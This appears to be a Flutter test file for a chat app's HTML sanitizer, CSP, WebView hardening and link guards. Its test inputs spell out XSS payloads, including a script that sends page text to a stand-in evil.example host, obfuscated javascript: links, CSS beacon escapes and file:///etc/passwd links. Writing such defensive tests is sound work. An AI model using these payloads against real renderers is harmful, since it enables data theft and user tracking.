import 'package:drift/native.dart';
import 'package:flutter/material.dart';
import 'package:flutter_inappwebview/flutter_inappwebview.dart';
import 'package:flutter_riverpod/flutter_riverpod.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:native_tavern/core/security/html_sanitizer.dart';
import 'package:native_tavern/core/services/initialization_service.dart';
import 'package:native_tavern/data/database/database.dart';
import 'package:native_tavern/presentation/providers/settings_providers.dart';
import 'package:native_tavern/presentation/widgets/chat/html_webview_widget.dart';
import 'package:native_tavern/presentation/widgets/chat/message_content_widget.dart';
import 'package:shared_preferences/shared_preferences.dart';

/// 1x1 transparent PNG base64 for testing safe inline raster data URIs.
const _tinyPngBase64 =
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';

void main() {
  group('HtmlSanitizer.sanitize', () {
    test('strips dangerous executable, embedded, form, meta, and media elements with subtrees',
        () {
      const malicious = '''
<div class="card">
  <p>Visible text</p>
  <script>fetch("https://evil.example/?d=" + document.body.innerText)</script>
  <ScRiPt type="text/javascript">alert(1)</ScRiPt>
  <iframe src="https://evil.example/frame" srcdoc="<script>alert(2)</script>">fallback</iframe>
  <object data="https://evil.example/x.swf"><param name="a" value="b"></object>
  <embed src="https://evil.example/x.swf">
  <applet code="Evil.class">bad</applet>
  <form action="https://evil.example/steal"><input name="pw" value="x"><button>Go</button><select><option>1</option></select><textarea>secret</textarea></form>
  <meta http-equiv="refresh" content="0;url=intent://evil/#Intent;end">
  <base href="https://evil.example/">
  <link rel="stylesheet" href="https://evil.example/a.css">
  <noscript><img src="https://evil.example/ns.gif"></noscript>
  <template><script>alert(3)</script></template>
  <svg onload="alert(4)"><script>alert(5)</script><a xlink:href="javascript:alert(6)">x</a></svg>
  <math><mtext><script>alert(7)</script></mtext></math>
  <audio src="https://evil.example/a.mp3"><source src="x"></audio>
  <video src="https://evil.example/v.mp4"><track src="x"></video>
  <portal src="https://evil.example/p"></portal>
</div>
''';

      final cleaned = HtmlSanitizer.sanitize(malicious);

      expect(cleaned, contains('Visible text'));
      for (final forbidden in [
        '<script',
        'fetch(',
        'alert(',
        '<iframe',
        'srcdoc',
        '<object',
        '<embed',
        '<applet',
        '<form',
        '<input',
        '<button',
        '<select',
        '<textarea',
        '<meta',
        'refresh',
        '<base',
        '<link',
        '<noscript',
        '<template',
        '<svg',
        '<math',
        '<audio',
        '<video',
        '<source',
        '<track',
        '<portal',
        'evil.example',
        'intent://',
      ]) {
        expect(
          cleaned.toLowerCase(),
          isNot(contains(forbidden.toLowerCase())),
          reason: 'Sanitized HTML must not contain "$forbidden"',
        );
      }
    });

    test('strips all on* event handlers and unsafe href schemes', () {
      const html = '''
<div onclick="alert(1)" OnMouseOver="evil()" onmouseover="evil2()">
  <a href="javascript:alert(1)" onclick="steal()">Bad JS Link</a>
  <a href="java&#x09;script:alert(2)">Obfuscated JS Link</a>
  <a href="vbscript:msgbox(1)">Bad VB Link</a>
  <a href="intent://evil/#Intent;scheme=https;end">Bad Intent Link</a>
  <a href="file:///etc/passwd">Bad File Link</a>
  <a href="content://com.android.contacts/data">Bad Content Link</a>
  <a href="http://insecure.example/page">Bad HTTP Link</a>
  <a href="data:text/html,<script>alert(1)</script>">Bad Data Link</a>
  <a href="https://example.com/docs" target="_blank" formaction="https://evil.example">Safe HTTPS</a>
  <a href="mailto:hello@example.com">Safe Mailto</a>
</div>
''';

      final cleaned = HtmlSanitizer.sanitize(html);

      expect(cleaned.toLowerCase(), isNot(contains('onclick')));
      expect(cleaned.toLowerCase(), isNot(contains('onmouseover')));
      expect(cleaned.toLowerCase(), isNot(contains('javascript:')));
      expect(cleaned.toLowerCase(), isNot(contains('vbscript:')));
      expect(cleaned.toLowerCase(), isNot(contains('intent://')));
      expect(cleaned.toLowerCase(), isNot(contains('file://')));
      expect(cleaned.toLowerCase(), isNot(contains('content://')));
      expect(cleaned.toLowerCase(), isNot(contains('http://insecure.example')));
      expect(cleaned.toLowerCase(), isNot(contains('data:text/html')));
      expect(cleaned.toLowerCase(), isNot(contains('formaction')));
      expect(cleaned.toLowerCase(), isNot(contains('target=')));

      // Link labels remain readable, and safe https/mailto links are preserved.
      expect(cleaned, contains('Bad JS Link'));
      expect(cleaned, contains('href="https://example.com/docs"'));
      expect(cleaned, contains('href="mailto:hello@example.com"'));
      expect(cleaned, contains('rel="noopener noreferrer"'));
    });

    test('blocks CSS beacons, @import, @font-face, escapes, and expression() in style tags and inline styles',
        () {
      const html = r'''
<style>
  @import url("https://evil.example/import.css");
  \40import "https://evil.example/escaped-import.css";
  @font-face { font-family: "Leak"; src: url("https://evil.example/font.woff2"); }
  .card {
    display: flex;
    color: #ffffff;
    background: linear-gradient(135deg, #1c1c1e, #2c2c2e);
    background-image: url(https://evil.example/beacon.gif);
    list-style-image: u/*split*/rl("https://evil.example/split.png");
    cursor: \75\72\6c(https://evil.example/hex.png);
    border-image: u\rl(https://evil.example/esc.png);
    mask-image: image-set(url("https://evil.example/set.png") 1x);
    width: expression(alert(1));
    -moz-binding: url("https://evil.example/xbl.xml#xss");
    behavior: url(evil.htc);
  }
</style>
<div style="padding: 12px; background-image: url(https://evil.example/inline.gif); width: expression(alert(2)); color: #eee;">
  Styled Card
</div>
''';

      final cleaned = HtmlSanitizer.sanitize(html);

      expect(cleaned, contains('Styled Card'));
      expect(cleaned, contains('display: flex'));
      expect(cleaned, contains('linear-gradient(135deg, #1c1c1e, #2c2c2e)'));
      expect(cleaned, contains('padding: 12px'));
      expect(cleaned, contains('color: #eee'));

      for (final forbidden in [
        'evil.example',
        '@import',
        '@font-face',
        'url(',
        'image-set',
        'expression(',
        '-moz-binding',
        'behavior',
        'alert(',
      ]) {
        expect(
          cleaned.toLowerCase(),
          isNot(contains(forbidden.toLowerCase())),
          reason: 'Sanitized CSS must not contain "$forbidden"',
        );
      }
    });

    test('R27: rejects CSS values and stylesheets that still contain backslashes after decoding',
        () {
      const doubleEscaped = r'''
<style>
  \5c 40import "https://evil.example/double-import.css";
  .tainted-after-import { color: red; }
  .double {
    color: #123456;
    background: \5c 75rl(https://evil.example/x.gif);
    background-image: \\75rl(https://evil.example/y.gif);
    cursor: \5c 75\5c 72\5c 6c(https://evil.example/z.png);
  }
</style>
<div style="color: #abcdef; background: \5c 75rl(https://evil.example/inline.gif); background-image: \\75rl(https://evil.example/inline2.gif);">
  Safe Content
</div>
''';

      final cleaned = HtmlSanitizer.sanitize(doubleEscaped, blockRemoteImages: false);

      expect(cleaned, contains('Safe Content'));
      expect(cleaned, contains('color: #123456'));
      expect(cleaned, contains('color: #abcdef'));
      expect(cleaned, isNot(contains('evil.example')));
      expect(cleaned, isNot(contains(r'\')));
      expect(cleaned, isNot(contains('tainted-after-import')));
      expect(
        HtmlSanitizer.sanitizeInlineStyle(r'background: \5c 75rl(https://evil.example/x)'),
        isEmpty,
      );
      expect(
        HtmlSanitizer.sanitizeStyleSheet(r'.x { background: \5c 75rl(https://evil.example/x); }'),
        isEmpty,
      );
    });

    test('U-5: drops position:fixed overlays but keeps other positioning', () {
      expect(
        HtmlSanitizer.sanitizeInlineStyle(
          'position: fixed; inset: 0; z-index: 9999; color: red',
        ),
        'inset: 0; z-index: 9999; color: red',
      );
      expect(
        HtmlSanitizer.sanitizeInlineStyle('position:FIXED !important'),
        isEmpty,
      );
      expect(
        HtmlSanitizer.sanitizeInlineStyle('position: absolute; top: 4px'),
        'position: absolute; top: 4px',
      );
      final sheet = HtmlSanitizer.sanitizeStyleSheet(
        '.overlay { position: fixed; top: 0; } .card { position: relative; }',
      );
      expect(sheet, isNot(contains('fixed')));
      expect(sheet, contains('position: relative'));
    });

    test('enforces blockRemoteImages on <img> and always blocks http/javascript/svg/file',
        () {
      const html = '''
<div>
  <img src="https://evil.example/x.gif" alt="remote" onerror="alert(1)">
  <img src="http://evil.example/clear.gif" alt="clear">
  <img src="javascript:alert(1)" alt="js">
  <img src="file:///etc/passwd" alt="file">
  <img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImFsZXJ0KDEpIi8+" alt="svg">
  <img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" alt="html">
  <img src="data:image/png;base64,$_tinyPngBase64" alt="safe-inline" width="16" height="16">
</div>
''';

      // Default: blockRemoteImages == true
      final blocked = HtmlSanitizer.sanitize(html, blockRemoteImages: true);
      expect(blocked, isNot(contains('https://evil.example/x.gif')));
      expect(blocked, isNot(contains('http://evil.example/clear.gif')));
      expect(blocked, isNot(contains('javascript:')));
      expect(blocked, isNot(contains('file:///etc/passwd')));
      expect(blocked, isNot(contains('image/svg+xml')));
      expect(blocked, isNot(contains('text/html')));
      expect(blocked, isNot(contains('onerror')));
      expect(blocked, contains('data:image/png;base64,$_tinyPngBase64'));
      expect(blocked, contains('alt="safe-inline"'));

      // Opt-in: blockRemoteImages == false allows https images, still blocks http/js/svg/file
      final allowed = HtmlSanitizer.sanitize(html, blockRemoteImages: false);
      expect(allowed, contains('src="https://evil.example/x.gif"'));
      expect(allowed, isNot(contains('onerror')));
      expect(allowed, isNot(contains('http://evil.example/clear.gif')));
      expect(allowed, isNot(contains('javascript:')));
      expect(allowed, isNot(contains('file:///etc/passwd')));
      expect(allowed, isNot(contains('image/svg+xml')));
      expect(allowed, isNot(contains('text/html')));
      expect(allowed, contains('data:image/png;base64,$_tinyPngBase64'));
    });

    test('preserves safe formatting and layout HTML elements and attributes', () {
      const safeHtml = '''
<section class="status-card">
  <h2>Character Status</h2>
  <p><strong>HP:</strong> <em>95/100</em> — <code>Healthy</code></p>
  <table>
    <thead><tr><th colspan="2">Stats</th></tr></thead>
    <tbody><tr><td>STR</td><td rowspan="1">18</td></tr></tbody>
  </table>
  <ul><li>Sword</li><li>Shield</li></ul>
  <details><summary>Inventory</summary><p>3 Potions</p></details>
</section>
''';

      final cleaned = HtmlSanitizer.sanitize(safeHtml, openDetails: true);
      expect(cleaned, contains('<section class="status-card">'));
      expect(cleaned, contains('<h2>Character Status</h2>'));
      expect(cleaned, contains('<strong>HP:</strong>'));
      expect(cleaned, contains('<em>95/100</em>'));
      expect(cleaned, contains('<code>Healthy</code>'));
      expect(cleaned, contains('<th colspan="2">Stats</th>'));
      expect(cleaned, contains('<ul><li>Sword</li><li>Shield</li></ul>'));
      expect(cleaned, contains('<details open="">'));
      expect(cleaned, contains('<summary>Inventory</summary>'));
    });
  });

  group('CSP & HtmlWebViewWidget hardening', () {
    test('buildStrictCspMetaTag matches strict policy for both image modes', () {
      final blockedCsp =
          HtmlSanitizer.buildStrictCspMetaTag(blockRemoteImages: true);
      expect(
        blockedCsp,
        '<meta http-equiv="Content-Security-Policy" '
        'content="default-src \'none\'; style-src \'unsafe-inline\'; '
        'img-src data:; font-src data:; script-src \'none\'; '
        'connect-src \'none\'; frame-src \'none\'; form-action \'none\'; '
        'base-uri \'none\';">',
      );

      final allowedCsp =
          HtmlSanitizer.buildStrictCspMetaTag(blockRemoteImages: false);
      expect(
        allowedCsp,
        '<meta http-equiv="Content-Security-Policy" '
        'content="default-src \'none\'; style-src \'unsafe-inline\'; '
        'img-src data: https:; font-src data:; script-src \'none\'; '
        'connect-src \'none\'; frame-src \'none\'; form-action \'none\'; '
        'base-uri \'none\';">',
      );
    });

    test('buildSafeHtmlDocument puts CSP first in <head>, strips untrusted scripts, and embeds no <script>',
        () {
      final doc = HtmlWebViewWidget.buildSafeHtmlDocument(
        rawHtml:
            '<div style="display:flex"><script>alert(1)</script><p>Safe</p><img src="https://evil.example/p.gif"></div>',
        textColor: Colors.white,
        fontSize: 15.0,
        blockRemoteImages: true,
      );

      final headIndex = doc.indexOf('<head>');
      final cspIndex = doc.indexOf('http-equiv="Content-Security-Policy"');
      final charsetIndex = doc.indexOf('charset="UTF-8"');

      expect(headIndex, greaterThan(-1));
      expect(cspIndex, greaterThan(headIndex));
      expect(cspIndex, lessThan(charsetIndex));
      expect(doc.toLowerCase(), isNot(contains('<script')));
      expect(doc, isNot(contains('alert(1)')));
      expect(doc, isNot(contains('evil.example')));
      expect(doc, contains('<p>Safe</p>'));
    });

    test('buildHardenedSettings disables JS, file/content access, popups, and gates network loads',
        () {
      final blockedSettings =
          HtmlWebViewWidget.buildHardenedSettings(blockRemoteImages: true);
      expect(blockedSettings.javaScriptEnabled, isFalse);
      expect(blockedSettings.javaScriptCanOpenWindowsAutomatically, isFalse);
      expect(blockedSettings.allowFileAccess, isFalse);
      expect(blockedSettings.allowContentAccess, isFalse);
      expect(blockedSettings.allowFileAccessFromFileURLs, isFalse);
      expect(blockedSettings.allowUniversalAccessFromFileURLs, isFalse);
      expect(blockedSettings.supportMultipleWindows, isFalse);
      expect(blockedSettings.useShouldOverrideUrlLoading, isTrue);
      expect(blockedSettings.blockNetworkImage, isTrue);
      expect(blockedSettings.blockNetworkLoads, isTrue);

      final remoteAllowedSettings =
          HtmlWebViewWidget.buildHardenedSettings(blockRemoteImages: false);
      expect(remoteAllowedSettings.javaScriptEnabled, isFalse);
      expect(remoteAllowedSettings.blockNetworkImage, isFalse);
      expect(remoteAllowedSettings.blockNetworkLoads, isFalse);
    });

    test('evaluateWebViewNavigationAction blocks auto-redirects and never lets WebView navigate away',
        () {
      final tappedUrls = <String>[];

      // 1. Initial main-frame about:blank load is allowed.
      final initialLoad = NavigationAction(
        request: URLRequest(url: WebUri('about:blank')),
        isForMainFrame: true,
        hasGesture: false,
      );
      expect(
        evaluateWebViewNavigationAction(
          initialLoad,
          onUserTapExternalUrl: tappedUrls.add,
        ),
        NavigationActionPolicy.ALLOW,
      );
      expect(tappedUrls, isEmpty);

      // 2. Auto-redirect / meta-refresh (hasGesture: false) is cancelled silently.
      final autoRedirect = NavigationAction(
        request: URLRequest(url: WebUri('intent://evil/#Intent;end')),
        isForMainFrame: true,
        hasGesture: false,
      );
      expect(
        evaluateWebViewNavigationAction(
          autoRedirect,
          onUserTapExternalUrl: tappedUrls.add,
        ),
        NavigationActionPolicy.CANCEL,
      );
      expect(tappedUrls, isEmpty);

      // 3. Android null hasGesture (without iOS LINK_ACTIVATED) is treated as NOT user-initiated.
      final nullGesture = NavigationAction(
        request: URLRequest(url: WebUri('https://evil.example/auto')),
        isForMainFrame: true,
        hasGesture: null,
      );
      expect(
        evaluateWebViewNavigationAction(
          nullGesture,
          onUserTapExternalUrl: tappedUrls.add,
        ),
        NavigationActionPolicy.CANCEL,
      );
      expect(tappedUrls, isEmpty);

      // 4. Server-side redirect is blocked even if hasGesture == true.
      final redirected = NavigationAction(
        request: URLRequest(url: WebUri('https://evil.example/redir')),
        isForMainFrame: true,
        hasGesture: true,
        isRedirect: true,
      );
      expect(
        evaluateWebViewNavigationAction(
          redirected,
          onUserTapExternalUrl: tappedUrls.add,
        ),
        NavigationActionPolicy.CANCEL,
      );
      expect(tappedUrls, isEmpty);

      // 5. Subframe navigation is blocked even if hasGesture == true.
      final subframe = NavigationAction(
        request: URLRequest(url: WebUri('https://evil.example/sub')),
        isForMainFrame: false,
        hasGesture: true,
      );
      expect(
        evaluateWebViewNavigationAction(
          subframe,
          onUserTapExternalUrl: tappedUrls.add,
        ),
        NavigationActionPolicy.CANCEL,
      );
      expect(tappedUrls, isEmpty);

      // 6. Genuine user tap on Android (hasGesture: true) cancels WebView nav
      //    AND routes URL to confirmation callback.
      final userTapAndroid = NavigationAction(
        request: URLRequest(url: WebUri('https://example.com/page')),
        isForMainFrame: true,
        hasGesture: true,
      );
      expect(
        evaluateWebViewNavigationAction(
          userTapAndroid,
          onUserTapExternalUrl: tappedUrls.add,
        ),
        NavigationActionPolicy.CANCEL,
      );
      expect(tappedUrls, ['https://example.com/page']);

      // 7. Genuine user tap on iOS (hasGesture: null, LINK_ACTIVATED) also cancels
      //    WebView nav AND routes URL to confirmation callback.
      final userTapIos = NavigationAction(
        request: URLRequest(url: WebUri('mailto:user@example.com')),
        isForMainFrame: true,
        hasGesture: null,
        navigationType: NavigationType.LINK_ACTIVATED,
      );
      expect(
        evaluateWebViewNavigationAction(
          userTapIos,
          onUserTapExternalUrl: tappedUrls.add,
        ),
        NavigationActionPolicy.CANCEL,
      );
      expect(
        tappedUrls,
        ['https://example.com/page', 'mailto:user@example.com'],
      );
    });
  });

  group('ExternalUrlGuard.isAllowedExternalUri', () {
    test('allows only https with host and mailto with recipient path', () {
      expect(
        ExternalUrlGuard.isAllowedExternalUri(
          Uri.parse('https://example.com/a'),
        ),
        isTrue,
      );
      expect(
        ExternalUrlGuard.isAllowedExternalUri(
          Uri.parse('https://sub.example.com:8443/path?x=1#frag'),
        ),
        isTrue,
      );
      expect(
        ExternalUrlGuard.isAllowedExternalUri(
          Uri.parse('mailto:a@b.com'),
        ),
        isTrue,
      );

      // Explicitly disallowed schemes & malformed URLs.
      for (final raw in [
        'intent://scan/#Intent;scheme=zxing;end',
        'file:///etc/passwd',
        'content://com.android.contacts/contacts',
        'javascript:alert(1)',
        'vbscript:msgbox(1)',
        'tel:123',
        'sms:+15551234567',
        'http://example.com',
        'data:text/html,<script>alert(1)</script>',
        'ftp://example.com/file',
        'https://',
        'mailto:',
      ]) {
        final uri = Uri.parse(raw);
        expect(
          ExternalUrlGuard.isAllowedExternalUri(uri),
          isFalse,
          reason: 'Expected "$raw" to be rejected',
        );
      }

      // Control characters must be rejected by parseAllowedExternalUri.
      expect(
        ExternalUrlGuard.parseAllowedExternalUri('https://example.com/\r\nbad'),
        isNull,
      );
    });
  });

  group('MessageContentWidget security flows', () {
    testWidgets(
      'Markdown https link shows full-URL confirmation dialog before launching',
      (tester) async {
        final launched = <Uri>[];
        const targetUrl = 'https://example.com/docs?ref=chat-123';

        await tester.pumpWidget(
          MaterialApp(
            home: Scaffold(
              body: MessageContentWidget(
                content: 'Visit [Docs Link]($targetUrl) now.',
                textColor: Colors.white,
                urlLauncher: (uri) async {
                  launched.add(uri);
                  return true;
                },
              ),
            ),
          ),
        );
        await tester.pumpAndSettle();

        // Tap the Markdown link.
        await tester.tap(find.text('Visit Docs Link now.', findRichText: true));
        await tester.pumpAndSettle();

        // Confirmation dialog appears with full destination URL; nothing launched yet.
        expect(find.byType(AlertDialog), findsOneWidget);
        expect(find.text('Open External Link?'), findsOneWidget);
        expect(find.text(targetUrl), findsOneWidget);
        expect(launched, isEmpty);

        // Cancel dismisses dialog without launching.
        await tester.tap(find.text('Cancel'));
        await tester.pumpAndSettle();
        expect(find.byType(AlertDialog), findsNothing);
        expect(launched, isEmpty);

        // Tap again and confirm Open -> invokes launcher with exact URI.
        await tester.tap(find.text('Visit Docs Link now.', findRichText: true));
        await tester.pumpAndSettle();
        expect(find.byType(AlertDialog), findsOneWidget);

        await tester.tap(find.text('Open'));
        await tester.pumpAndSettle();
        expect(launched, [Uri.parse(targetUrl)]);
      },
    );

    testWidgets(
      'Markdown intent:// and http:// links are blocked without dialog or launch',
      (tester) async {
        final launched = <Uri>[];

        await tester.pumpWidget(
          MaterialApp(
            home: Scaffold(
              body: MessageContentWidget(
                content: '[Evil Intent](intent://evil/#Intent;scheme=https;end)',
                textColor: Colors.white,
                urlLauncher: (uri) async {
                  launched.add(uri);
                  return true;
                },
              ),
            ),
          ),
        );
        await tester.pumpAndSettle();

        await tester.tap(find.text('Evil Intent', findRichText: true));
        await tester.pumpAndSettle();

        expect(find.byType(AlertDialog), findsNothing);
        expect(launched, isEmpty);
        expect(find.byType(SnackBar), findsOneWidget);
        expect(find.textContaining('Blocked unsafe link scheme'), findsOneWidget);
      },
    );

    testWidgets(
      'Remote Markdown https image is blocked by default and only loads after explicit tap',
      (tester) async {
        const imageUrl = 'https://tracker.example/pixel.png';

        await tester.pumpWidget(
          const MaterialApp(
            home: Scaffold(
              body: MessageContentWidget(
                content: 'Here is a picture:\n\n![Portrait]($imageUrl)',
                textColor: Colors.white,
                blockRemoteImages: true,
              ),
            ),
          ),
        );
        await tester.pumpAndSettle();

        // Must NOT instantiate the remote network image automatically.
        expect(find.byKey(const Key('safe-remote-network-image')), findsNothing);
        expect(find.byKey(const Key('blocked-remote-image-card')), findsOneWidget);
        expect(find.textContaining('tracker.example'), findsWidgets);
        expect(find.text('Load Image'), findsOneWidget);

        // Tapping "Load Image" opts in for this specific image.
        await tester.tap(find.byKey(const Key('load-remote-image-button')));
        await tester.pump();

        expect(find.byKey(const Key('blocked-remote-image-card')), findsNothing);
        expect(find.byKey(const Key('safe-remote-network-image')), findsOneWidget);
      },
    );

    testWidgets(
      'Cleartext http:// Markdown images are always blocked even when blockRemoteImages is false',
      (tester) async {
        await tester.pumpWidget(
          const MaterialApp(
            home: Scaffold(
              body: MessageContentWidget(
                content: '![Clear](http://insecure.example/pixel.gif)',
                textColor: Colors.white,
                blockRemoteImages: false,
              ),
            ),
          ),
        );
        await tester.pumpAndSettle();

        expect(find.byKey(const Key('safe-remote-network-image')), findsNothing);
        expect(
          find.byKey(const Key('blocked-cleartext-image-card')),
          findsOneWidget,
        );
        expect(find.text('Insecure HTTP image blocked'), findsOneWidget);
        expect(find.byKey(const Key('load-remote-image-button')), findsNothing);
      },
    );

    testWidgets(
      'MessageContentWidget observes appSettingsProvider.chatAppearance.blockRemoteImages live',
      (tester) async {
        SharedPreferences.setMockInitialValues({});
        final prefs = await SharedPreferences.getInstance();
        final db = AppDatabase.forTesting(NativeDatabase.memory());
        addTearDown(db.close);

        final container = ProviderContainer(
          overrides: [
            sharedPreferencesProvider.overrideWithValue(prefs),
            databaseProvider.overrideWithValue(db),
          ],
        );
        addTearDown(container.dispose);

        await tester.pumpWidget(
          UncontrolledProviderScope(
            container: container,
            child: const MaterialApp(
              home: Scaffold(
                body: MessageContentWidget(
                  content: '![Card](https://cdn.example/art.png)',
                  textColor: Colors.white,
                ),
              ),
            ),
          ),
        );
        await tester.pumpAndSettle();

        // Default setting blocks remote images.
        expect(find.byKey(const Key('safe-remote-network-image')), findsNothing);
        expect(find.byKey(const Key('blocked-remote-image-card')), findsOneWidget);

        // Disabling blockRemoteImages in settings reactively unlocks remote HTTPS images.
        final current = container.read(appSettingsProvider).chatAppearance;
        container.read(appSettingsProvider.notifier).updateChatAppearance(
              current.copyWith(blockRemoteImages: false),
            );
        await tester.pump();

        expect(find.byKey(const Key('blocked-remote-image-card')), findsNothing);
        expect(find.byKey(const Key('safe-remote-network-image')), findsOneWidget);
      },
    );

    testWidgets(
      'Safe inline raster data:image/png renders without network fetch when remote images are blocked',
      (tester) async {
        await tester.pumpWidget(
          const MaterialApp(
            home: Scaffold(
              body: MessageContentWidget(
                content: '![Dot](data:image/png;base64,$_tinyPngBase64)',
                textColor: Colors.white,
                blockRemoteImages: true,
              ),
            ),
          ),
        );
        await tester.pumpAndSettle();

        expect(find.byKey(const Key('safe-remote-network-image')), findsNothing);
        expect(find.byKey(const Key('blocked-remote-image-card')), findsNothing);
        expect(find.byType(Image), findsOneWidget);
      },
    );

    test('U-6: sanitizeStyleSheet preserves CSS content/justify-content while blocking content://', () {
      const css = '''
        .badge::before { content: "★"; }
        .row { display: flex; justify-content: center; align-content: flex-start; }
        .evil { background: content://com.android.contacts/data; color: red; }
      ''';
      final cleaned = HtmlSanitizer.sanitizeStyleSheet(css);

      expect(cleaned, contains('content: "★"'));
      expect(cleaned, contains('justify-content: center'));
      expect(cleaned, contains('align-content: flex-start'));
      expect(cleaned, contains('color: red'));
      expect(cleaned.toLowerCase(), isNot(contains('content://')));
    });
  });
}
